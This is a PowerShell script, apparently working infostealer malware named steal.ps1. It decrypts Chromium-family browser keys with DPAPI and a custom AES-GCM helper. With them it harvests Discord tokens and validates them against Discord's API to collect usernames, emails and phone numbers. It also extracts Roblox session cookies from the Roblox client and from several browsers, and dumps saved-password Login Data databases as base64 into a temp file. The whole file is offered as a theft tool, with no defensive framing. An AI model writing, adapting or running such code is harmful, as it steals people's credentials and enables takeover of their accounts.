# =====================================================================
# steal.ps1 — Discord tokens, Roblox cookies, browser Login Data
# Windows 11, PowerShell 5.1+, run as logged-in user
# =====================================================================
$ErrorActionPreference = "SilentlyContinue"

$outfile = Join-Path $env:TEMP "steal_result.txt"
Set-Content -Path $outfile -Value "DEBUG|start" -Force

Add-Type -AssemblyName System.Security

# --- C# GCM decrypt helper (AES-GCM with Chrome's nonce layout) ---
$gcmSrc = @"
using System;
using System.Security.Cryptography;
public class Gcm {
    public static byte[] Decrypt(byte[] key, byte[] nonce, byte[] ct) {
        using (var aes = Aes.Create()) {
            aes.Key = key; aes.Mode = CipherMode.ECB; aes.Padding = PaddingMode.None;
            byte[] o = new byte[ct.Length];
            byte[] c = new byte[16]; Array.Copy(nonce, c, 12); c[15] = 2;
            using (var e = aes.CreateEncryptor()) {
                for (int i = 0; i < ct.Length; i += 16) {
                    byte[] k = e.TransformFinalBlock(c, 0, 16);
                    int n = Math.Min(16, ct.Length - i);
                    for (int j = 0; j < n; j++) o[i + j] = (byte)(ct[i + j] ^ k[j]);
                    for (int j = 15; j >= 12; j--) { if (++c[j] != 0) break; }
                }
            }
            return o;
        }
    }
}
"@
Add-Type -TypeDefinition $gcmSrc -Language CSharp

# --- pull the DPAPI-wrapped AES key out of a Chrome-family Local State ---
function Get-OsCryptKey([string]$UserDataDir) {
    $ls = Join-Path $UserDataDir "Local State"
    if (!(Test-Path $ls)) { return $null }
    try {
        $j = Get-Content $ls -Raw -EA Stop | ConvertFrom-Json
        $ek = $j.os_crypt.encrypted_key
        if (!$ek) { return $null }
        $b = [Convert]::FromBase64String($ek)
        if ($b.Length -le 5) { return $null }
        $pfx = [Text.Encoding]::ASCII.GetString($b, 0, 3)
        if ($pfx -ne "DPA") { return $null }   # v20/v11 ABE prefix = not plain DPAPI
        return [Security.Cryptography.ProtectedData]::Unprotect($b[5..($b.Length-1)], $null, [Security.Cryptography.DataProtectionScope]::CurrentUser)
    } catch { return $null }
}

# --- decrypt a v10/v11 AES-GCM blob with the key ---
function Decrypt-V10([byte[]]$Key, [byte[]]$Blob) {
    if (!$Key -or !$Blob -or $Blob.Length -lt 31) { return $null }
    $pfx = [Text.Encoding]::ASCII.GetString($Blob, 0, 3)
    if ($pfx -ne "v10" -and $pfx -ne "v11") { return $null }
    try {
        $nonce = $Blob[3..14]
        $ct    = $Blob[15..($Blob.Length-17)]
        $pt    = [Gcm]::Decrypt($Key, $nonce, $ct)
        return ([Text.Encoding]::UTF8.GetString($pt)).TrimEnd([char]0)
    } catch { return $null }
}

# =====================================================================
# --- DISCORD TOKENS ---
# =====================================================================
$appdata = $env:APPDATA
$tokens  = @{}

$discordInstalls = @(
    @{ Name = "discord";       Path = "$appdata\discord" },
    @{ Name = "discordptb";    Path = "$appdata\discordptb" },
    @{ Name = "discordcanary"; Path = "$appdata\discordcanary" }
)

foreach ($inst in $discordInstalls) {
    $ldb = Join-Path $inst.Path "Local Storage\leveldb"
    if (!(Test-Path $ldb)) { continue }

    $mk = Get-OsCryptKey $inst.Path
    if ($mk) { Add-Content $outfile "DEBUG|$($inst.Name)|mk=ok" }
    else      { Add-Content $outfile "DEBUG|$($inst.Name)|mk=null" }

    Get-ChildItem $ldb | Where-Object { $_.Name -match '\.(ldb|log)$' } | ForEach-Object {
        $raw = $null
        try {
            $fs = [IO.File]::Open($_.FullName, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::ReadWrite)
            $sr = New-Object IO.StreamReader($fs); $raw = $sr.ReadToEnd(); $sr.Close(); $fs.Close()
        } catch { return }
        if (!$raw) { return }

        # path A — plaintext "token":"..."
        foreach ($m in [regex]::Matches($raw, '"token"\s*:\s*"([^"]+)"')) {
            $t = $m.Groups[1].Value
            if ($t.Length -gt 40 -and !$tokens.ContainsKey($t)) { $tokens[$t] = $t }
        }

        # path B — dQw4w9WgXcQ:<b64> encrypted blob
        if ($mk) {
            foreach ($m in [regex]::Matches($raw, 'dQw4w9WgXcQ:([A-Za-z0-9+/=]{40,400})')) {
                $b64 = $m.Groups[1].Value
                while ($b64.Length % 4 -ne 0) { $b64 += '=' }
                try {
                    $eb = [Convert]::FromBase64String($b64)
                    if ($eb.Length -lt 80) { continue }
                    $t = Decrypt-V10 -Key $mk -Blob $eb
                    if ($t -and $t.Length -gt 40 -and !$tokens.ContainsKey($t)) { $tokens[$t] = $t }
                } catch {}
            }
        }
    }
}

Add-Content $outfile "DEBUG|tokens_found=$($tokens.Count)"

foreach ($t in $tokens.Keys) {
    try {
        $r = Invoke-RestMethod 'https://discord.com/api/v9/users/@me' -Headers @{ 'Authorization' = $t } -TimeoutSec 5
        if ($r.username) {
            Add-Content $outfile "DISCORD|$($r.username)|$($r.email)|$($r.phone)|$($r.id)|$t"
        }
    } catch {}
}

# =====================================================================
# --- ROBLOX COOKIES (.dat files) ---
# =====================================================================
function Write-Roblox {
    param([string]$Prefix, [string]$Cookie)
    Add-Content $outfile "$Prefix|$($Cookie.Trim())"
}

$l = $env:LOCALAPPDATA
$seenCookies = @{}

function Extract-CookieFromDat([string]$Raw) {
    $val = $null
    if ($Raw -match '"CookiesData"\s*:\s*"([^"]+)"') {
        try {
            $eb = [Convert]::FromBase64String($Matches[1])
            $db = [Security.Cryptography.ProtectedData]::Unprotect($eb, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
            $val = [Text.Encoding]::UTF8.GetString($db)
        } catch {}
    }
    if (!$val -and $Raw -match 'ROBLOSECURITY["\s:=]+([^"\\\r\n;]+)') { $val = "ROBLOSECURITY=$($Matches[1])" }
    if (!$val -and $Raw -match '\.ROBLOSECURITY\s*=\s*([^;"\\\r\n]+)') { $val = $Matches[1] }
    if (!$val -and $Raw -match '(_\|WARNING[^\s;"\\]+)') { $val = $Matches[1] }
    if ($val) {
        if ($val -match '(_\|WARNING[^\s;]+)') { return $Matches[1] }
        if ($val -match '\.ROBLOSECURITY\s*=\s*([^;"\r\n]+)') { return $Matches[1] }
        return $val
    }
    return $null
}

foreach ($rp in @("$l\Roblox\LocalStorage\robloxcookies.dat", "$env:USERPROFILE\AppData\Local\Roblox\LocalStorage\robloxcookies.dat")) {
    if (-not (Test-Path $rp)) { continue }
    try {
        $raw = Get-Content $rp -Raw
        $c = Extract-CookieFromDat $raw
        if ($c -and !$seenCookies.ContainsKey($c)) {
            $seenCookies[$c] = 1
            Write-Roblox -Prefix "ROBLOX" -Cookie $c
        }
    } catch {}
}

# GDK / UWP Roblox
$msPaths = @("$l\RobloxPCGDK\LocalStorage\RobloxCookies.dat")
foreach ($pkgRoot in @("$l\Packages")) {
    if (Test-Path $pkgRoot) {
        Get-ChildItem "$pkgRoot\ROBLOXCorporation.RobloxGDK_*" -Directory -EA SilentlyContinue | ForEach-Object {
            $cp = Join-Path $_.FullName "LocalState\RobloxCookies.dat"
            if (Test-Path $cp) { $msPaths += $cp }
        }
    }
}
foreach ($rp in $msPaths) {
    if (-not (Test-Path $rp)) { continue }
    try {
        $raw = Get-Content $rp -Raw
        $c = Extract-CookieFromDat $raw
        if ($c -and !$seenCookies.ContainsKey($c)) {
            $seenCookies[$c] = 1
            Write-Roblox -Prefix "ROBLOXMS" -Cookie $c
        }
    } catch {}
}

# Browser Roblox cookies (Chrome/Edge/Brave/Opera + Firefox)
$browserRoots = @(
    @{ Name = "Chrome";  Path = "$l\Google\Chrome\User Data";  Chromium = $true },
    @{ Name = "Edge";    Path = "$l\Microsoft\Edge\User Data"; Chromium = $true },
    @{ Name = "Brave";   Path = "$l\BraveSoftware\Brave-Browser\User Data"; Chromium = $true },
    @{ Name = "Opera";   Path = "$env:APPDATA\Opera Software\Opera Stable"; Chromium = $true },
    @{ Name = "OperaGX"; Path = "$env:APPDATA\Opera Software\Opera GX Stable"; Chromium = $true },
    @{ Name = "Firefox"; Path = "$env:APPDATA\Mozilla\Firefox\Profiles"; Chromium = $false }
)

foreach ($br in $browserRoots) {
    if (!(Test-Path $br.Path)) { continue }

    if ($br.Chromium) {
        $key = Get-OsCryptKey $br.Path
        if (!$key) { Add-Content $outfile "DEBUG|cookie|$($br.Name)|nokey" }

        $dbs = @()
        $dflt = Join-Path $br.Path "Default\Cookies"
        if (Test-Path $dflt) { $dbs += $dflt }
        Get-ChildItem $br.Path -Recurse -Filter "Cookies" -File -EA SilentlyContinue | ForEach-Object {
            if ($dbs -notcontains $_.FullName) { $dbs += $_.FullName }
        }

        foreach ($db in $dbs) {
            $tmp = Join-Path $env:TEMP ("ck_" + [Guid]::NewGuid().ToString("N") + ".db")
            try {
                $fs = [IO.File]::Open($db, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::ReadWrite)
                $ms = New-Object IO.MemoryStream; $fs.CopyTo($ms); $fs.Close()
                [IO.File]::WriteAllBytes($tmp, $ms.ToArray()); $ms.Close()
            } catch { continue }
            try {
                $bytes = [IO.File]::ReadAllBytes($tmp)
                $ascii = [Text.Encoding]::ASCII.GetString($bytes)
                $pos = 0
                while (($pos = $ascii.IndexOf("ROBLOSECURITY", $pos)) -ge 0) {
                    $chunk = $ascii.Substring($pos, [Math]::Min(4096, $ascii.Length - $pos))
                    $m = [regex]::Match($chunk, 'v1[01][A-Za-z0-9+/=]{40,400}')
                    if ($m.Success -and $key) {
                        $dec = Decrypt-V10 -Key $key -Blob ([Text.Encoding]::ASCII.GetBytes($m.Value))
                        if ($dec -and $dec.Length -gt 20 -and !$seenCookies.ContainsKey($dec)) {
                            $seenCookies[$dec] = 1
                            Write-Roblox -Prefix "ROBLOX" -Cookie $dec
                        }
                    }
                    $pos += 13
                }
            } catch {}
            Remove-Item $tmp -Force -EA SilentlyContinue
        }
    } else {
        $ffDbs = Get-ChildItem $br.Path -Recurse -Filter "cookies.sqlite" -File -EA SilentlyContinue | Select-Object -ExpandProperty FullName
        foreach ($db in $ffDbs) {
            $tmp = Join-Path $env:TEMP ("ff_" + [Guid]::NewGuid().ToString("N") + ".db")
            try { Copy-Item $db $tmp -Force } catch { continue }
            try {
                $bytes = [IO.File]::ReadAllBytes($tmp)
                $ascii = [Text.Encoding]::ASCII.GetString($bytes)
                $pos = 0
                while (($pos = $ascii.IndexOf("ROBLOSECURITY", $pos)) -ge 0) {
                    $chunk = $ascii.Substring($pos, [Math]::Min(1024, $ascii.Length - $pos))
                    $m = [regex]::Match($chunk, '_\|WARNING[^\s;"'']+')
                    if ($m.Success -and !$seenCookies.ContainsKey($m.Value)) {
                        $seenCookies[$m.Value] = 1
                        Write-Roblox -Prefix "ROBLOX" -Cookie $m.Value
                    }
                    $pos += 13
                }
            } catch {}
            Remove-Item $tmp -Force -EA SilentlyContinue
        }
    }
}

Add-Content $outfile "DEBUG|cookies_found=$($seenCookies.Count)"

# =====================================================================
# --- BROWSER LOGIN DATA ---
# =====================================================================
$browsers = @(
    @{ Name = "Chrome";  Path = "$l\Google\Chrome\User Data" },
    @{ Name = "Edge";    Path = "$l\Microsoft\Edge\User Data" },
    @{ Name = "Brave";   Path = "$l\BraveSoftware\Brave-Browser\User Data" },
    @{ Name = "Opera";   Path = "$env:APPDATA\Opera Software\Opera Stable" },
    @{ Name = "OperaGX"; Path = "$env:APPDATA\Opera Software\Opera GX Stable" }
)
foreach ($br in $browsers) {
    if (!(Test-Path $br.Path)) { continue }
    $lp = Join-Path $br.Path "Default\Login Data"
    if (!(Test-Path $lp)) { $lp = Join-Path $br.Path "Login Data" }
    if (!(Test-Path $lp)) { continue }
    $copied = $false
    $tmp = Join-Path $env:TEMP "ld_$([Guid]::NewGuid()).db"
    try { Copy-Item $lp $tmp -Force -EA Stop; $copied = $true } catch {}
    if (!$copied) { continue }
    try {
        $rawBytes = [IO.File]::ReadAllBytes($tmp)
        if ($rawBytes.Length -gt 800000) {
            Add-Content $outfile "PASSWORD|$($br.Name)|TOO_LARGE|$($rawBytes.Length)|"
        } else {
            $b64 = [Convert]::ToBase64String($rawBytes)
            Add-Content $outfile "PASSWORD|$($br.Name)|RAW_DB||$b64"
        }
    } catch {}
    Remove-Item $tmp -Force -EA SilentlyContinue
}

Add-Content $outfile "FINAL|done"
